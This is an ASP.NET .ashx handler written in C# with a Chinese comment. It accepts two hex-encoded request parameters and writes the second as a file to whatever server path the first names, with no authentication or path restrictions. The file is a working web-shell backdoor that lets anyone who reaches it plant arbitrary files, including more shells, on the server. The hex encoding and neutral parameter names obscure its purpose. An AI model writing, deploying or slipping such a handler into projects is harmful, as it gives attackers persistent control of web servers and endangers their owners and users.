<%@ WebHandler Language="C#" Class="Handler" %>
using System;
using System.Web;
using System.IO;
using System.Text;

public class Handler : IHttpHandler {
    public void ProcessRequest (HttpContext context) {
        context.Response.ContentType = "text/plain";
        try {
            // 直接从 Request 对象读取参数 p1 (文件名Hex) 和 p2 (内容Hex)
            string p1 = context.Request["p1"];
            string p2 = context.Request["p2"];
            if (string.IsNullOrEmpty(p1)) return;

            string path = H(p1);
            string data = H(p2);
            if (!Path.IsPathRooted(path)) path = context.Server.MapPath(path);
            
            File.WriteAllText(path, data, new UTF8Encoding(false));
            context.Response.Write("success");
        } catch (Exception ex) { context.Response.Write("fail: " + ex.Message); }
    }
    private string H(string h) {
        byte[] b = new byte[h.Length / 2];
        for (int i = 0; i < h.Length; i += 2) b[i / 2] = Convert.ToByte(h.Substring(i, 2), 16);
        return Encoding.UTF8.GetString(b);
    }
    public bool IsReusable { get { return false; } }
}